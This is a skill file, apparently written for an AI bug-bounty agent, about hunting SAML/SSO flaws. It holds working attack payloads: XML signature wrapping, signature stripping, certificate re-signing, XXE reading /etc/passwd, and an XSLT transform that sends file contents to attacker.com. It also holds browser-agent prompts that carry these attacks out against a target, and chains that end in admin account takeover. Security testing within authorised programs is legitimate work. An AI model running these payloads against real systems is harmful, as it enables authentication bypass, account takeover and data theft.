---
name: hunt-saml
sources: github
description: "Hunt SAML / SSO attacks. Patterns: XML Signature Wrapping (XSW1-XSW8) — modify Assertion while keeping Signature valid, comment injection in NameID, signature stripping, certificate faking, token recipient confusion across SPs, XSLT transformation before sig validation, XXE in assertion, NameID manipulation, key confusion, audience-restriction bypass, replay attack. Tools: SAML Raider Burp extension, samlmagic. Detection: /saml endpoint, /Shibboleth.sso, /sso/saml/, ADFS. Validate: account takeover via altered NameID, admin role injection via AttributeStatement. Real examples on Auth0, Okta, Microsoft, custom SAML. Use when hunting SSO flows, when AssertionConsumerService is reachable, chaining IdP-trust to SP-impersonation."
---
> ## READ COMPLETENESS (MANDATORY)
> This file may exceed the ~50 KB reader limit and be shown truncated.
> If the content below stops abruptly (or you cannot see the END-OF-SKILL
> marker at the bottom), continue reading from the cutoff via `offset`/`limit`
> until you reach that marker. Never test/payload/report before you have seen it.


## 20. SAML / SSO ATTACKS
> SSO bugs frequently pay High–Critical. XML parsers are notoriously inconsistent.

### Attack Surface
```bash
# Find SAML endpoints
cat $RECON_BASE/$TARGET/urls.txt | grep -iE "saml|sso|login.*redirect|oauth|idp|sp"
# Key endpoints: /saml/acs (assertion consumer service), /sso/saml, /auth/saml/callback

# Google dorks for SAML surfaces
inurl:"/saml2?SAMLRequest="
inurl:"/simplesaml/module.php/core/loginuserpass.php?AuthState="
inurl:"simplesaml/saml2/idp"

# Burp search to find b64 SAML in traffic
#  PHNhbWx -> base64decode -> '<saml'
#  PD94bWw -> base64decode -> '<?xml'
```

### Attack 1: XML Signature Wrapping (XSW)
```xml
<!-- BEFORE: valid assertion by user@company.com -->
<saml:Response>
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- Valid, covers ID=legit --></ds:Signature>
  </saml:Assertion>
</saml:Response>

<!-- AFTER: inject evil assertion. Signature still validates (covers #legit).
     App processes the FIRST assertion found = evil. -->
<saml:Response>
  <saml:Assertion ID="evil">
    <NameID>admin@company.com</NameID>  <!-- Attacker-controlled -->
  </saml:Assertion>
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- Valid --></ds:Signature>
  </saml:Assertion>
</saml:Response>
```

**XSW variants (choose the right one per target library):**
```
XSW #1 — clone entire Response, insert original Signature as child of cloned Response.
          Parser validates Signature on original, but uses topmost Response element.
XSW #2 — same as #1 but uses a detached Signature instead of enveloping.
XSW #3 — clone Assertion (not Response), insert as first child of root Response element.
XSW #4 — clone Assertion, original Assertion becomes child of the cloned Assertion.
XSW #5 — cloned Assertion wraps the Signature, which in turn wraps the original Assertion.
XSW #6 — same position as #5 but nesting arrangement differs.
XSW #7 — clone Assertion inside an `<Extensions>` child element (bypasses OpenSAML schema validation).
XSW #8 — use a less-restrictive XML element (not Extensions) as the wrapper.
```
Try all 8 via SAMLRaider's "Apply XSW" button; change the top (malicious) assertion NameID to the victim account.

### Attack 2: Comment Injection in NameID
```xml
<!-- XML strips comments before passing to app -->
<NameID>admin<!---->@company.com</NameID>
<!-- Signature computed over: "admin@company.com" (with comment) -->
<!-- App receives: "admin@company.com" (comment stripped) -->
<!-- Works when signer and processor handle comments differently -->
```

**Variant II — registration-time injection:**
```
1. Register a new account on the SP with NameID = "admin@company.com<!--comment-->"
2. SP stores the NameID (with comment) in its user database
3. Some downstream systems strip the comment when rendering/processing
4. Your account may get admin privileges
```
The comment can also go at the end: `admin@company.com<!--comment-->@evil.com` — the SP sees `admin@company.com` while the signature validates over the full string.

### Attack 3: Signature Stripping
```
1. Decode SAMLResponse: echo "BASE64" | base64 -d | xmllint --format - > saml.xml
2. Delete the entire <Signature> element
3. Change NameID to admin@company.com
4. Re-encode: cat saml.xml | gzip | base64 -w0 (or just base64 -w0)
5. Submit — if server doesn't verify signature presence = admin ATO
```

### Attack 4: XXE in SAML Assertion
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<saml:Assertion>
  <NameID>&xxe;</NameID>
</saml:Assertion>
```

### Attack 5: NameID Manipulation
```
Test these NameID values:
- admin@company.com (generic admin)
- administrator@company.com
- support@target.com
- Any email found in disclosed reports for this program
- ${7*7} (SSTI if NameID gets rendered in a template)
```

### Attack 6: Certificate Faking
```
1. Intercept SAML Response in SAMLRaider
2. Click "Send Certificate to SAML Raider Certs"
3. In Certs tab, highlight the cert → "Save and Self-Sign"
4. Back in proxy: select self-signed cert from XML Signature dropdown
5. "Remove Signatures" → then "(Re-)Sign Message" with your cert
6. If accepted, you can sign arbitrary assertions = full ATO
```

### Attack 7: Token Recipient Confusion
Tests whether the SP validates the `Recipient` attribute on `<SubjectConfirmationData>`.
```
Prerequisites: Two SPs share the same IdP (or attacker-controlled SP + target SP)

Exploit 1 — cross-SP token reuse:
  1. Log into Legit-SP (where you have an account), capture SAML token
  2. Submit the same token to Target-SP
  3. If Target-SP doesn't validate the Recipient URL, you're authenticated

Exploit 2 — lure victim to attacker's SP:
  1. Set up S_bad as a federated SP with the same IdP
  2. Lure victim (target user) to register with S_bad
  3. Capture victim's SAML token from S_bad
  4. Submit token to Target-SP → victim's account accessed
```

### Attack 8: XSLT Transformation in SAML
XSLT runs BEFORE signature verification in some implementations.
```xml
<!-- Inject inside <ds:Transforms> in the SAML assertion -->
<ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
  ...
    <ds:Transforms>
      <ds:Transform>
        <xsl:stylesheet xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
          <xsl:template match="doc">
            <xsl:variable name="file" select="unparsed-text('/etc/passwd')"/>
            <xsl:variable name="escaped" select="encode-for-uri($file)"/>
            <xsl:variable name="attackerUrl" select="'http://attacker.com/'"/>
            <xsl:variable name="exploitUrl" select="concat($attackerUrl,$escaped)"/>
            <xsl:value-of select="unparsed-text($exploitUrl)"/>
          </xsl:template>
        </xsl:stylesheet>
      </ds:Transform>
    </ds:Transforms>
  ...
</ds:Signature>
```
File-read / SSRF via XSLT — does NOT require a valid signature to succeed.

### Tools
```bash
# SAMLRaider (Burp extension) — automated XSW testing
# BApp Store → SAMLRaider → intercept SAMLResponse → SAML Raider tab

# Manual workflow:
echo "BASE64_SAML" | base64 -d > saml.xml
# Edit saml.xml
base64 -w0 saml.xml  # Re-encode
# URL-encode the result before sending as SAMLResponse parameter
```

### SAML Triage
```
XSW successful        = Critical (ATO any user)
Sig stripping         = Critical (ATO any user)
Certificate faking    = Critical (full ATO if accepted)
Token recipient conf  = Critical (cross-SP account access)
Comment injection     = High (ATO admin)
XSLT transformation   = High (file read / SSRF)
XXE in assertion      = High (file read / SSRF)
NameID manip          = Medium/High (depends on what NameID maps to)
```

---

## Browser-Use Automation

SAML/SSO flows are inherently browser-based. Use the headed browser to validate redirect flows, token acceptance, and cross-IdP behavior:

### Validate redirect_uri navigation
```bash
openswarm-browser \
  "Navigate to https://target.com/sso/saml?SAMLRequest=... and follow the \
   redirect chain. Report the final URL after the SAML assertion is processed. \
   Check if the browser stayed on the legitimate host or was redirected to an attacker URL."
```

### Test SAML assertion replay
```bash
openswarm-browser \
  "Log in via SAML at https://target.com/saml/acs and capture the session cookie. \
   Then open a new tab and submit the same SAMLResponse again. \
   Report if a new session is issued (replay accepted) or if the assertion is rejected."
```

### Test signature stripping
```bash
openswarm-browser \
  "Capture a valid SAMLResponse from https://target.com/saml/acs. \
   Modify it by removing the ds:Signature element, changing the NameID to admin@target.com, \
   and re-encode as base64. Submit the modified assertion. \
   Report if the server accepts the unsigned assertion."
```

### Test certificate faking
```bash
openswarm-browser \
  "Log into https://target.com/saml/acs with a valid account. \
   Capture the SAMLResponse, extract the X.509 certificate, generate a new \
   self-signed cert with the same Subject/Issuer, and re-sign the assertion. \
   Submit the re-signed assertion. Report if it's accepted."
```

### Test XSLT injection
```bash
openswarm-browser \
  "Capture a SAMLResponse from https://target.com/saml/acs. \
   Insert the XSLT stylesheet payload inside <ds:Transforms> (before signature \
   verification). Submit the modified assertion. Report if the server makes an \
   outbound request to attacker.com or leaks file contents in the response."
```

> **Note:** The headed browser runs on `DISPLAY=:0`. For headless execution, set `DISPLAY=:99` or use Xvfb.

## Validation Subagent

Before logging a finding, spawn a dedicated subagent to independently confirm exploitability:

1. Pass all evidence (URL, parameters, request/response, payload) to the subagent.
2. The subagent must independently reproduce the PoC — not just restate the hypothesis.
3. **Always use headed browser for SAML flow validation** — SSO redirect flows cannot be fully tested with curl/Burp alone. The browser preserves IdP cookies, follows redirects, and executes JavaScript that server-side testing misses.
4. If blind/OOB is required, the subagent must start an interactsh listener and demonstrate out-of-band callback before the finding is logged.
5. Only after validation succeeds, capture evidence, assign severity, and log the finding.

This gate prevents false positives, hallucinated impact, and non-reproducible findings from entering the report.

## Related Skills & Chains

- **`hunt-ato`** — SAML XSW with absent audience-restriction validation is the canonical SP-impersonation-of-admin chain. Chain primitive: XSW1 attack relocates signed assertion to a secondary position + injects evil assertion with `NameID=admin@target.com` in primary position + SP processes first assertion (the evil one) + SP doesn't validate `<AudienceRestriction>` so an assertion intended for IdP-A is accepted by SP-B → admin ATO across federated tenant boundary.
- **`hunt-auth-bypass`** — SAML signature-stripping is the textbook auth-bypass pattern; this skill provides the SAML mechanics, hunt-auth-bypass provides the broader bypass-discipline. Chain primitive: capture valid SAMLResponse → regex-strip `<ds:Signature>` element entirely → modify `<NameID>` to admin → re-encode base64 → POST to `/saml/acs` → SP wantAssertionsSigned=false silently accepts → admin session issued without any cryptographic challenge.
- **`hunt-oauth`** — SAML-fronted OAuth issuers turn assertion-level bugs into token-level ATO. Chain primitive: SP issues OAuth bearer tokens after SAML assertion validation + XSW alters NameID to admin → SP's token endpoint issues OAuth token bearing admin claims → all downstream OAuth-scoped APIs (admin API, billing API, user-management API) grant admin access from a single forged assertion.
- **`hunt-xxe`** — SAML assertions ARE XML; XXE in the assertion parser is a separate chain on top of XSW. Chain primitive: SAML parser without `disallow-doctype-decl` + `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` in assertion + `<NameID>&xxe;</NameID>` → SP renders/logs NameID → /etc/passwd contents leak in error response or audit log → file-read primitive on SAML SP infrastructure.
- **`security-arsenal`** — Pull the SAML/XSW Payload Catalog (XSW1-XSW8 templates, comment-injection variants for libxml/Xerces/MSXML parser differences, signature-wrapping with multiple Reference elements, key-confusion payloads where attacker-IdP-signed assertions are accepted by trust-naive SPs) and the always-rejected list for "SAMLResponse accepted on the wrong endpoint" claims that don't actually validate.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on a SAML "vulnerability" that only modifies non-security-relevant attributes (display name, locale) without altering NameID, AuthnContext, or role-bearing AttributeStatements. Theoretical XML manipulation that doesn't cross an authorization boundary is Informational, not Critical — the auth-decision-changing step is the gate.

---

<!-- END-OF-SKILL v1.0 — If you cannot see this marker, you did NOT read the full file. Continue reading (offset/limit) until you reach it before any testing. -->


